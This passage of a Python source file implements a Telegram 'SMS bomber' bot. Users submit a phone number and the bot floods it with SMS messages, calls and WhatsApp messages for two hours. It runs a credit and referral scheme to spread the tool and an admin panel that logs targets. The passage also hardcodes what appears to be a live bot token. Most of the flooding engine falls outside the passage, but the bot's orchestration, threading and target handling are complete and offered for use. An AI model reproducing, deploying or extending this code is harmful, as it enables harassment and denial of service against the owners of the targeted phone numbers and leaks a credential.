                print(f"⚡ [{int(elapsed)}s] SMS:{self.stats['sms']:,} Calls:{self.stats['call']:,} WA:{self.stats['whatsapp']:,} | Rate:{rate}/sec")
            
            time.sleep(1)
        
        # Stop all threads
        stop_event.set()
        for t in threads:
            t.join(timeout=0.5)
        
        end_bomb(bomb_id)
        print(f"✅ ATTACK COMPLETED! Total: {self.stats['sms'] + self.stats['call'] + self.stats['whatsapp']:,}")
        
        if bomb_id in self.stop_events:
            del self.stop_events[bomb_id]

# Initialize bomber
bomber = UltraFastBomber()

# ==================== TELEGRAM BOT ====================
if BOT_TOKEN == "8954856442:AAGaPIlF8Z7gWmf-RL4H7IOCv8w27Hoxa4w":
    print("✅ Bot token verified!")
else:
    print("❌ Invalid token!")
    exit(1)

bot = TeleBot(BOT_TOKEN)
active_sessions = {}

def check_channel_membership(user_id: int) -> bool:
    try:
        member = bot.get_chat_member(CHANNEL_ID, user_id)
        return member.status in ['member', 'administrator', 'creator']
    except:
        return False

def format_time(seconds: int) -> str:
    hours = seconds // 3600
    minutes = (seconds % 3600) // 60
    seconds = seconds % 60
    return f"{hours:02d}:{minutes:02d}:{seconds:02d}"

def create_progress_bar(percentage: int, length: int = 10) -> str:
    filled = int(length * percentage / 100)
    empty = length - filled
    return "█" * filled + "░" * empty

def get_user_stats(user_id: int) -> Dict:
    user = get_user(user_id)
    if not user:
        return None
    
    with sqlite3.connect(DB_NAME) as conn:
        cursor = conn.cursor()
        cursor.execute('SELECT COUNT(*) FROM bombs WHERE user_id = ?', (user_id,))
        total_bombs = cursor.fetchone()[0]
        cursor.execute('SELECT COUNT(*) FROM referrals WHERE referrer_id = ? AND credit_claimed = 1', (user_id,))
        successful_refs = cursor.fetchone()[0]
        cursor.execute('SELECT COUNT(*) FROM referrals WHERE referrer_id = ? AND credit_claimed = 0', (user_id,))
        pending_refs = cursor.fetchone()[0]
        cursor.execute('SELECT SUM(sms_sent) FROM bombs WHERE user_id = ?', (user_id,))
        total_sms = cursor.fetchone()[0] or 0
        cursor.execute('SELECT SUM(calls_made) FROM bombs WHERE user_id = ?', (user_id,))
        total_calls = cursor.fetchone()[0] or 0
        cursor.execute('SELECT SUM(whatsapp_sent) FROM bombs WHERE user_id = ?', (user_id,))
        total_whatsapp = cursor.fetchone()[0] or 0
    
    return {
        'credits': user[4],
        'total_bombs': total_bombs,
        'successful_refs': successful_refs,
        'pending_refs': pending_refs,
        'join_date': user[6],
        'total_sms': total_sms,
        'total_calls': total_calls,
        'total_whatsapp': total_whatsapp
    }

def get_referral_link(user_id: int) -> str:
    bot_username = bot.get_me().username
    return f"https://t.me/{bot_username}?start=ref{user_id}"

@bot.message_handler(commands=['start'])
def handle_start(message):
    user_id = message.from_user.id
    username = message.from_user.username or ""
    first_name = message.from_user.first_name or ""
    last_name = message.from_user.last_name or ""
    
    referred_by = None
    if len(message.text.split()) > 1 and message.text.split()[1].startswith('ref'):
        try:
            referred_by = int(message.text.split()[1][3:])
            if referred_by != user_id and get_user(referred_by):
                add_referral(referred_by, user_id)
        except:
            pass
    
    create_user(user_id, username, first_name, last_name, referred_by)
    
    if not check_channel_membership(user_id):
        keyboard = InlineKeyboardMarkup()
        keyboard.add(InlineKeyboardButton("✅ Join Channel", url=f"https://t.me/{CHANNEL_ID[1:]}"))
        keyboard.add(InlineKeyboardButton("✅ I've Joined", callback_data="check_membership"))
        
        bot.send_message(
            message.chat.id,
            f"👋 Welcome *{first_name}*!\n\n"
            f"📢 To use this bot, please join our channel first:\n"
            f"{CHANNEL_ID}\n\n"
            f"After joining, click 'I've Joined' button below.",
            parse_mode='Markdown',
            reply_markup=keyboard
        )
    else:
        approve_user(user_id)
        show_main_menu(message)

@bot.callback_query_handler(func=lambda call: call.data == "check_membership")
def handle_membership_check(call):
    if check_channel_membership(call.from_user.id):
        approve_user(call.from_user.id)
        bot.answer_callback_query(call.id, "✅ Verified! Welcome to the bot!")
        show_main_menu(call.message)
    else:
        bot.answer_callback_query(call.id, "❌ Please join the channel first!")

def show_main_menu(message):
    user_id = message.from_user.id
    user = get_user(user_id)
    
    if not user or not user[7]:
        handle_start(message)
        return
    
    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("💣 START BOMBING", callback_data="start_bombing"),
        InlineKeyboardButton("🛑 STOP BOMBING", callback_data="stop_bombing")
    )
    keyboard.add(
        InlineKeyboardButton("📊 Profile", callback_data="profile"),
        InlineKeyboardButton("📈 Referral", callback_data="referral")
    )
    keyboard.add(
        InlineKeyboardButton("🆘 Help", callback_data="help"),
        InlineKeyboardButton("📞 Contact Admin", callback_data="contact_admin")
    )
    
    if user_id in ADMIN_IDS:
        keyboard.add(InlineKeyboardButton("👑 Admin Panel", callback_data="admin_panel"))
    
    bot.send_message(
        message.chat.id,
        f"🔥 *INFINITE SPEED BOMBER* 🔥\n\n"
        f"👤 User: {message.from_user.first_name}\n"
        f"💎 Credits: *{user[4]}*\n"
        f"⚡ Speed: *INFINITE (NO LIMITS)*\n"
        f"🎯 SMS APIs: *{TOTAL_SMS}*\n"
        f"📞 Voice APIs: *{TOTAL_VOICE}*\n"
        f"💬 WhatsApp APIs: *{TOTAL_WA}*\n"
        f"🚀 Threads: *{MAX_WORKERS}*\n\n"
        f"*💥 FEATURES:*\n"
        f"• ∞ Infinite speed (no batch limits)\n"
        f"• {MAX_WORKERS}+ parallel attacks\n"
        f"• SMS + Calls + WhatsApp together\n"
        f"• 2 hours continuous attack\n"
        f"• Real-time statistics\n"
        f"• Stop anytime\n\n"
        f"*⚠️ ULTRA-FAST MODE ACTIVE*",
        parse_mode='Markdown',
        reply_markup=keyboard
    )

@bot.callback_query_handler(func=lambda call: call.data == "start_bombing")
def handle_start_bombing(call):
    user_id = call.from_user.id
    user = get_user(user_id)
    
    if not user:
        bot.answer_callback_query(call.id, "❌ User not found!")
        return
    
    if user[4] <= 0:
        bot.answer_callback_query(call.id, "❌ Not enough credits! Use /refer to get more.")
        return
    
    msg = bot.send_message(
        call.message.chat.id,
        "💣 *ENTER TARGET NUMBER*\n\n"
        "Send me the 10-digit phone number (without +91)\n"
        "Example: `9876543210`\n\n"
        "Type /cancel to abort",
        parse_mode='Markdown'
    )
    bot.register_next_step_handler(msg, process_target_number)

def process_target_number(message):
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Bombing cancelled.")
        return
    
    phone = message.text.strip()
    
    if not phone.isdigit() or len(phone) != 10:
        bot.send_message(
            message.chat.id,
            "❌ Invalid phone number! Please send a valid 10-digit number.\n"
            "Example: `9876543210`",
            parse_mode='Markdown'
        )
        bot.register_next_step_handler(message, process_target_number)
        return
    
    user_id = message.from_user.id
    user = get_user(user_id)
    
    update_user_credits(user_id, -1)
    start_bombing(user_id, phone, message.chat.id)
    
    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("🛑 STOP BOMBING", callback_data=f"stop_{user_id}"))
    
    bot.send_message(
        message.chat.id,
        f"💥 *INFINITE BOMBING STARTED!* 💥\n\n"
        f"🎯 Target: `{phone}`\n"
        f"⏰ Duration: 2 hours\n"
        f"💎 Credits left: *{user[4] - 1}*\n"
        f"⚡ Speed: *INFINITE (NO LIMITS)*\n"
        f"🚀 Threads: *{MAX_WORKERS}*\n"
        f"🎯 APIs: *{TOTAL_APIS}*\n\n"
        f"🔥 *DESTROYING TARGET...* 🔥",
        parse_mode='Markdown',
        reply_markup=keyboard
    )

def start_bombing(user_id: int, phone: str, chat_id: int):
    bomb_id = add_bomb_record(user_id, phone)
    add_admin_notification(user_id, phone)
    
    active_sessions[user_id] = {
        'bomb_id': bomb_id,
        'chat_id': chat_id,
        'start_time': time.time(),
        'phone': phone,
        'is_active': True
    }
    
    def run_bombing():
        bomber.start_massive_attack(phone, bomb_id, user_id)
        if user_id in active_sessions:
            active_sessions[user_id]['is_active'] = False
    
    threading.Thread(target=run_bombing, daemon=True).start()
    threading.Thread(target=send_progress_updates, args=(user_id, chat_id, phone, bomb_id), daemon=True).start()

def send_progress_updates(user_id: int, chat_id: int, phone: str, bomb_id: int):
    start_time = time.time()
    max_duration = 2 * 3600
    message_id = None
    
    while user_id in active_sessions and active_sessions[user_id].get('is_active', False):
        elapsed = time.time() - start_time
        remaining = max_duration - elapsed
        
        if remaining <= 0:
            break
        
        percentage = (elapsed / max_duration) * 100
        progress_bar = create_progress_bar(percentage)
        
        with sqlite3.connect(DB_NAME) as conn:
            cursor = conn.cursor()
            cursor.execute('SELECT sms_sent, calls_made, whatsapp_sent FROM bombs WHERE bomb_id = ?', (bomb_id,))
            sms, calls, whatsapp = cursor.fetchone()
        
        total = sms + calls + whatsapp
        
        if elapsed > 0:
            rate = int(total / elapsed)
        else:
            rate = 0
        
        message = (
            f"💥 *INFINITE BOMBING* 💥\n\n"
            f"🎯 Target: `{phone}`\n"
            f"⏰ Time left: {format_time(int(remaining))}\n"
            f"📊 Progress: {progress_bar} {percentage:.1f}%\n\n"
            f"📈 *STATISTICS:*\n"
            f"• 📱 SMS: *{sms:,}*\n"
            f"• 📞 Calls: *{calls:,}*\n"
            f"• 💬 WhatsApp: *{whatsapp:,}*\n"
            f"• 🎯 TOTAL: *{total:,}*\n\n"
            f"⚡ *CURRENT RATE:*\n"
            f"• {rate} attacks/second\n\n"
            f"🔥 *STATUS:* DESTROYING TARGET..."
        )
        
        try:
            if message_id is None:
                msg = bot.send_message(chat_id, message, parse_mode='Markdown')
                message_id = msg.message_id
            else:
                bot.edit_message_text(message, chat_id, message_id, parse_mode='Markdown')
        except:
            pass
        
        time.sleep(2)
    
    if user_id in active_sessions and active_sessions[user_id].get('is_active', False):
        with sqlite3.connect(DB_NAME) as conn:
            cursor = conn.cursor()
            cursor.execute('SELECT sms_sent, calls_made, whatsapp_sent FROM bombs WHERE bomb_id = ?', (bomb_id,))
            sms, calls, whatsapp = cursor.fetchone()
            total = sms + calls + whatsapp
        
        completion_msg = (
            f"✅ *BOMBING COMPLETED!*\n\n"
            f"🎯 Target: `{phone}`\n"
            f"⏰ Duration: 2 hours\n"
            f"🎯 Total Attacks: *{total:,}*\n"
            f"📱 SMS: {sms:,} | 📞 Calls: {calls:,} | 💬 WhatsApp: {whatsapp:,}\n\n"
            f"📊 Check /profile for full statistics"
        )
        bot.send_message(chat_id, completion_msg, parse_mode='Markdown')
        active_sessions[user_id]['is_active'] = False

@bot.callback_query_handler(func=lambda call: call.data.startswith("stop_") or call.data == "stop_bombing")
def handle_stop_bombing(call):
    try:
        if call.data == "stop_bombing":
            user_id = call.from_user.id
        else:
            user_id = int(call.data.split("_")[1])
        
        session = active_sessions.get(user_id)
        if session and session.get('bomb_id') in bomber.stop_events:
            bomber.stop_events[session['bomb_id']].set()
            bot.answer_callback_query(call.id, "✅ Bombing stopped!")
            bot.send_message(call.message.chat.id, "🛑 Bombing session stopped. Credit already deducted.")
        else:
            bot.answer_callback_query(call.id, "❌ No active bombing session!")
    except Exception as e:
        bot.answer_callback_query(call.id, f"❌ Error!")

@bot.callback_query_handler(func=lambda call: call.data == "profile")
def handle_profile(call):
    user_id = call.from_user.id
    stats = get_user_stats(user_id)
    
    if not stats:
        bot.answer_callback_query(call.id, "❌ User not found!")
        return
    
    total_attacks = stats['total_sms'] + stats['total_calls'] + stats['total_whatsapp']
    
    message = (
        f"📊 *YOUR PROFILE*\n\n"
        f"👤 User ID: `{user_id}`\n"
        f"💎 Credits: *{stats['credits']}*\n"
        f"💣 Total Bombs: *{stats['total_bombs']}*\n"
        f"🎯 Total Attacks: *{total_attacks:,}*\n\n"
        f"📈 *Detailed Stats:*\n"
        f"• 📱 SMS Sent: {stats['total_sms']:,}\n"
        f"• 📞 Calls Made: {stats['total_calls']:,}\n"
        f"• 💬 WhatsApp: {stats['total_whatsapp']:,}\n\n"
        f"📥 *Referral System:*\n"
        f"• Successful: {stats['successful_refs']}\n"
        f"• Pending: {stats['pending_refs']}\n"
        f"📅 Joined: {stats['join_date'].split()[0] if stats['join_date'] else 'Unknown'}\n\n"
        f"*Get More Credits:*\n"
        f"Use /refer to get your referral link"
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "referral")
def handle_referral(call):
    user_id = call.from_user.id
    ref_link = get_referral_link(user_id)
    
    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("📤 Share Link", url=f"https://t.me/share/url?url={ref_link}&text=Join%20this%20infinite%20speed%20SMS%20bomber%20bot!"))
    keyboard.add(InlineKeyboardButton("◀️ Back", callback_data="back_to_menu"))
    
    message = (
        f"📈 *REFERRAL SYSTEM*\n\n"
        f"🔗 Your referral link:\n`{ref_link}`\n\n"
        f"*How it works:*\n"
        f"1️⃣ Share your link with friends\n"
        f"2️⃣ When they join using your link\n"
        f"3️⃣ You get *1 credit* automatically\n"
        f"4️⃣ They get 2 starting credits\n\n"
        f"*Your Benefits:*\n"
        f"• Unlimited credits potential\n"
        f"• Track referrals in /profile\n"
        f"• Credits added instantly"
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown', reply_markup=keyboard)
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "help")
def handle_help(call):
    message = (
        f"🆘 *INFINITE SPEED BOMBER - HELP*\n\n"
        f"*How to use:*\n"
        f"1️⃣ Join our channel (required)\n"
        f"2️⃣ Use /start to begin\n"
        f"3️⃣ Click 'START BOMBING'\n"
        f"4️⃣ Enter target number\n"
        f"5️⃣ Bombing starts instantly!\n\n"
        f"*🔥 SPEED FEATURES:*\n"
        f"• {MAX_WORKERS}+ concurrent threads\n"
        f"• 0ms delay between attacks (INFINITE)\n"
        f"• SMS + Calls + WhatsApp together\n"
        f"• 2 hour continuous attack\n"
        f"• Real-time progress tracking\n"
        f"• Stop anytime\n\n"
        f"*💎 Credits System:*\n"
        f"• Start with 2 credits\n"
        f"• 1 credit = 2 hours infinite bombing\n"
        f"• Credit deducted when bombing starts\n"
        f"• Get more via referrals (/refer)\n\n"
        f"*📝 Commands:*\n"
        f"/start - Start bot\n"
        f"/profile - Your stats\n"
        f"/refer - Referral link\n"
        f"/credits - Check credits\n"
        f"/help - This message"
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "contact_admin")
def handle_contact_admin(call):
    message = (
        f"📞 *CONTACT ADMIN*\n\n"
        f"*Admin:* {OWNER_USERNAME}\n\n"
        f"*Reasons to contact:*\n"
        f"• Report bugs/issues\n"
        f"• Request more credits\n"
        f"• Partnership inquiries\n"
        f"• General questions\n\n"
        f"*Response Time:*\n"
        f"• Usually within 24 hours\n"
        f"• Please be patient\n\n"
        f"*Note:* Don't spam the admin!"
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "admin_panel")
def handle_admin_panel(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("📊 Stats", callback_data="admin_stats"),
        InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast"),
        InlineKeyboardButton("➕ Add Credits", callback_data="admin_add_credits"),
        InlineKeyboardButton("➖ Remove Credits", callback_data="admin_remove_credits"),
        InlineKeyboardButton("👥 Users", callback_data="admin_users"),
        InlineKeyboardButton("📈 Referrals", callback_data="admin_referrals"),
        InlineKeyboardButton("◀️ Back", callback_data="back_to_menu")
    )
    
    bot.send_message(
        call.message.chat.id,
        "👑 *ADMIN PANEL*\n\nSelect an option below:",
        parse_mode='Markdown',
        reply_markup=keyboard
    )
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "admin_stats")
def handle_admin_stats(call):
    with sqlite3.connect(DB_NAME) as conn:
        cursor = conn.cursor()
        cursor.execute('SELECT COUNT(*) FROM users')
        total_users = cursor.fetchone()[0]
        cursor.execute('SELECT COUNT(*) FROM users WHERE DATE(join_date) = DATE("now")')
        new_today = cursor.fetchone()[0]
        cursor.execute('SELECT COUNT(*) FROM bombs')
        total_bombs = cursor.fetchone()[0]
        cursor.execute('SELECT COUNT(*) FROM bombs WHERE is_active = 1')
        active_bombs = cursor.fetchone()[0]
        cursor.execute('SELECT SUM(sms_sent + calls_made + whatsapp_sent) FROM bombs')
        total_attacks = cursor.fetchone()[0] or 0
        cursor.execute('SELECT SUM(credits) FROM users')
        total_credits = cursor.fetchone()[0] or 0
    
    message = (
        f"📊 *ADMIN STATISTICS*\n\n"
        f"👥 Total Users: *{total_users}*\n"
        f"🆕 New Today: *{new_today}*\n"
        f"💣 Total Bombs: *{total_bombs}*\n"
        f"⚡ Active Bombs: *{active_bombs}*\n"
        f"🎯 Total Attacks: *{total_attacks:,}*\n"
        f"💎 Total Credits: *{total_credits}*\n"
        f"🤖 Bot: @{bot.get_me().username}\n"
        f"📢 Channel: {CHANNEL_ID}"
    )
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "admin_broadcast")
def handle_admin_broadcast(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    msg = bot.send_message(
        call.message.chat.id,
        "📢 *SEND BROADCAST MESSAGE*\n\n"
        "Send the message you want to broadcast to all users.\n"
        "You can use Markdown formatting.\n\n"
        "Type /cancel to abort",
        parse_mode='Markdown'
    )
    bot.register_next_step_handler(msg, process_broadcast)

def process_broadcast(message):
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Broadcast cancelled.")
        return
    
    with sqlite3.connect(DB_NAME) as conn:
        cursor = conn.cursor()
        cursor.execute('SELECT user_id FROM users')
        users = cursor.fetchall()
    
    total = len(users)
    successful = 0
    failed = 0
    
    bot.send_message(message.chat.id, f"📤 Broadcasting to {total} users...")
    
    for user_tuple in users:
        try:
            bot.copy_message(user_tuple[0], message.chat.id, message.message_id)
            successful += 1
        except:
            failed += 1
        time.sleep(0.05)
    
    bot.send_message(
        message.chat.id,
        f"✅ *BROADCAST COMPLETE*\n\n"
        f"📤 Sent to: *{successful}* users\n"
        f"❌ Failed: *{failed}* users\n"
        f"📊 Success Rate: *{(successful/total*100):.1f}%*",
        parse_mode='Markdown'
    )

@bot.callback_query_handler(func=lambda call: call.data == "admin_add_credits")
def handle_admin_add_credits(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    msg = bot.send_message(
        call.message.chat.id,
        "➕ *ADD CREDITS*\n\n"
        "Send user ID and amount separated by space:\n"
        "`user_id amount`\n\n"
        "Example: `123456789 5`\n"
        "Type /cancel to abort",
        parse_mode='Markdown'
    )
    bot.register_next_step_handler(msg, process_add_credits)

def process_add_credits(message):
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Operation cancelled.")
        return
    
    try:
        parts = message.text.split()
        user_id = int(parts[0])
        amount = int(parts[1])
        update_user_credits(user_id, amount)
        user = get_user(user_id)
        bot.send_message(
            message.chat.id,
            f"✅ Added *{amount} credits* to user `{user_id}`\n"
            f"💰 User now has *{user[4]}* credits",
            parse_mode='Markdown'
        )
    except:
        bot.send_message(message.chat.id, "❌ Invalid format! Use: `user_id amount`", parse_mode='Markdown')

@bot.callback_query_handler(func=lambda call: call.data == "admin_remove_credits")
def handle_admin_remove_credits(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    msg = bot.send_message(
        call.message.chat.id,
        "➖ *REMOVE CREDITS*\n\n"
        "Send user ID and amount separated by space:\n"
        "`user_id amount`\n\n"
        "Example: `123456789 2`\n"
        "Type /cancel to abort",
        parse_mode='Markdown'
    )
    bot.register_next_step_handler(msg, process_remove_credits)

def process_remove_credits(message):
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Operation cancelled.")
        return
    
    try:
        parts = message.text.split()
        user_id = int(parts[0])
        amount = int(parts[1])
        update_user_credits(user_id, -amount)
        user = get_user(user_id)
        bot.send_message(
            message.chat.id,
            f"✅ Removed *{amount} credits* from user `{user_id}`\n"
            f"💰 User now has *{user[4]}* credits",
            parse_mode='Markdown'
        )
    except:
        bot.send_message(message.chat.id, "❌ Invalid format! Use: `user_id amount`", parse_mode='Markdown')

@bot.callback_query_handler(func=lambda call: call.data == "admin_users")
def handle_admin_users(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    users = get_all_users()
    
    if not users:
        bot.send_message(call.message.chat.id, "❌ No users found!")
        return
    
    message = "👥 *ALL USERS*\n\n"
    for i, (uid, username, first_name, credits) in enumerate(users[:50], 1):
        username_display = f"@{username}" if username else "No username"
        message += f"{i}. {first_name} ({username_display})\n"
        message += f"   🆔 ID: `{uid}` | 💎 Credits: {credits}\n\n"
    
    if len(users) > 50:
        message += f"... and {len(users) - 50} more users"
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "admin_referrals")
def handle_admin_referrals(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    
    with sqlite3.connect(DB_NAME) as conn:
        cursor = conn.cursor()
        cursor.execute('SELECT COUNT(*) FROM referrals')
        total_refs = cursor.fetchone()[0]
        cursor.execute('SELECT COUNT(*) FROM referrals WHERE credit_claimed = 1')
        claimed_refs = cursor.fetchone()[0]
        cursor.execute('SELECT COUNT(*) FROM referrals WHERE credit_claimed = 0')
        pending_refs = cursor.fetchone()[0]
        cursor.execute('''
            SELECT referrer_id, COUNT(*) as count 
            FROM referrals 
            GROUP BY referrer_id 
            ORDER BY count DESC 
            LIMIT 10
        ''')
        top_referrers = cursor.fetchall()
    
    message = (
        f"📈 *REFERRAL STATISTICS*\n\n"
        f"📊 Total Referrals: *{total_refs}*\n"
        f"✅ Claimed: *{claimed_refs}*\n"
        f"⏳ Pending: *{pending_refs}*\n\n"
        f"🏆 *TOP 10 REFERRERS:*\n"
    )
    
    for i, (ref_id, count) in enumerate(top_referrers, 1):
        user_info = get_user(ref_id)
        if user_info:
            username = user_info[1] or "Unknown"
            first_name = user_info[2] or "Unknown"
            message += f"{i}. {first_name} (@{username})\n"
            message += f"   🆔 ID: `{ref_id}` | 👥 Referrals: {count}\n\n"
        else:
            message += f"{i}. User `{ref_id}` | 👥 Referrals: {count}\n\n"
    
    bot.send_message(call.message.chat.id, message, parse_mode='Markdown')
    bot.answer_callback_query(call.id)

@bot.callback_query_handler(func=lambda call: call.data == "back_to_menu")
def handle_back_to_menu(call):
    show_main_menu(call.message)
    bot.answer_callback_query(call.id)

@bot.message_handler(commands=['profile'])
def command_profile(message):
    class MockCall:
        def __init__(self, user, msg):
            self.from_user = user
            self.message = msg
            self.id = "1"
            self.data = "profile"
        def answer_callback_query(self, text):
            pass
    handle_profile(MockCall(message.from_user, message))

@bot.message_handler(commands=['refer'])
def command_refer(message):
    user_id = message.from_user.id
    ref_link = get_referral_link(user_id)
    
    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("📤 Share Link", url=f"https://t.me/share/url?url={ref_link}&text=Join%20this%20infinite%20speed%20SMS%20bomber%20bot!"))
    
    bot.send_message(
        message.chat.id,
        f"📈 *YOUR REFERRAL LINK*\n\n"
        f"🔗 `{ref_link}`\n\n"
        f"*How it works:*\n"
        f"• Share your link with friends\n"
        f"• When they join using your link\n"
        f"• You get *1 credit* automatically\n"
        f"• They get 2 starting credits\n\n"
        f"*Note:* Check /profile for your referral stats",
        parse_mode='Markdown',
        reply_markup=keyboard
    )

@bot.message_handler(commands=['credits'])
def command_credits(message):
    user = get_user(message.from_user.id)
    if user:
        bot.send_message(
            message.chat.id,
            f"💎 *YOUR CREDITS*\n\n"
            f"Available: *{user[4]}*\n"
            f"Each bomb (2 hours): *1 credit*\n\n"
            f"*Credit System:*\n"
            f"• Credit deducted when bombing starts\n"
            f"• Even if stopped early\n"
            f"• Get more via /refer\n\n"
            f"*Note:* Admin can modify credits",
            parse_mode='Markdown'
        )
    else:
        bot.send_message(message.chat.id, "❌ User not found! Use /start first.")

@bot.message_handler(commands=['help'])
def command_help(message):
    class MockCall:
        def __init__(self, user, msg):
            self.from_user = user
            self.message = msg
            self.id = "1"
            self.data = "help"
        def answer_callback_query(self, text):
            pass
    handle_help(MockCall(message.from_user, message))

@bot.message_handler(commands=['admin'])
def command_admin(message):
    class MockCall:
        def __init__(self, user, msg):
            self.from_user = user
            self.message = msg
            self.id = "1"
            self.data = "admin_panel"
        def answer_callback_query(self, text):
            pass
    handle_admin_panel(MockCall(message.from_user, message))

def check_admin_notifications():
    while True:
        try:
            notifications = get_pending_admin_notifications()
            for notification in notifications:
                notification_id, user_id, target_number, start_time, notified = notification
                user_info = get_user(user_id)
                if user_info:
                    username = user_info[1] or "Unknown"
                    first_name = user_info[2] or "Unknown"
                    for admin_id in ADMIN_IDS:
                        try:
                            bot.send_message(
                                admin_id,
                                f"🚨 *BOMBING ALERT*\n\n"
                                f"👤 User: {first_name} (@{username})\n"
                                f"🆔 ID: `{user_id}`\n"
                                f"🎯 Target: `{target_number}`\n"
                                f"⏰ Started: {start_time}",
                                parse_mode='Markdown'
                            )
                        except:
                            pass
                mark_notification_sent(notification_id)
        except:
            pass
        time.sleep(60)

def check_pending_referrals():
    while True:
        try:
            with sqlite3.connect(DB_NAME) as conn:
                cursor = conn.cursor()
                cursor.execute('''
                    SELECT r.referrer_id, r.referred_id 
                    FROM referrals r
                    JOIN users u ON r.referred_id = u.user_id
                    WHERE r.credit_claimed = 0 AND u.is_approved = 1
                    LIMIT 10
                ''')
                pending_refs = cursor.fetchall()
                
                for referrer_id, referred_id in pending_refs:
                    claim_referral_credit(referrer_id, referred_id)
                    try:
                        referred_user = get_user(referred_id)
                        referred_name = referred_user[2] if referred_user else "Unknown"
                        updated_user = get_user(referrer_id)
                        bot.send_message(
                            referrer_id,
                            f"🎉 *REFERRAL CREDIT EARNED!*\n\n"
                            f"User *{referred_name}* joined using your link!\n"
                            f"You received *1 credit*!\n"
                            f"Total credits now: *{updated_user[4] if updated_user else '?'}*",
                            parse_mode='Markdown'
                        )
                    except:
                        pass
        except:
            pass
        time.sleep(30)

if __name__ == "__main__":
    init_db()
    
    for admin_id in ADMIN_IDS:
        create_user(admin_id, "admin", "Admin")
        user = get_user(admin_id)
        if user and user[4] < 9999:
            update_user_credits(admin_id, 9999 - user[4])
    
    threading.Thread(target=check_admin_notifications, daemon=True).start()
    threading.Thread(target=check_pending_referrals, daemon=True).start()
    
    print("=" * 60)
    print("🔥 INFINITE SPEED BOMBER - NO LIMITS EDITION 🔥")
    print("=" * 60)
    print(f"📱 SMS APIs: {TOTAL_SMS}")
    print(f"📞 Voice APIs: {TOTAL_VOICE}")
    print(f"💬 WhatsApp APIs: {TOTAL_WA}")
    print(f"🚀 Max Threads: {MAX_WORKERS}")
    print(f"⚡ Delay: {'NONE (INFINITE)' if NO_DELAY else 'MINIMAL'}")
    print(f"🤖 Bot: @{bot.get_me().username}")
    print("=" * 60)
    print("⚠️  READY FOR MASSIVE ATTACK!")
    print("=" * 60)
    
    try:
        bot.infinity_polling()
    except Exception as e:
        print(f"❌ Bot error: {e}")
        time.sleep(5)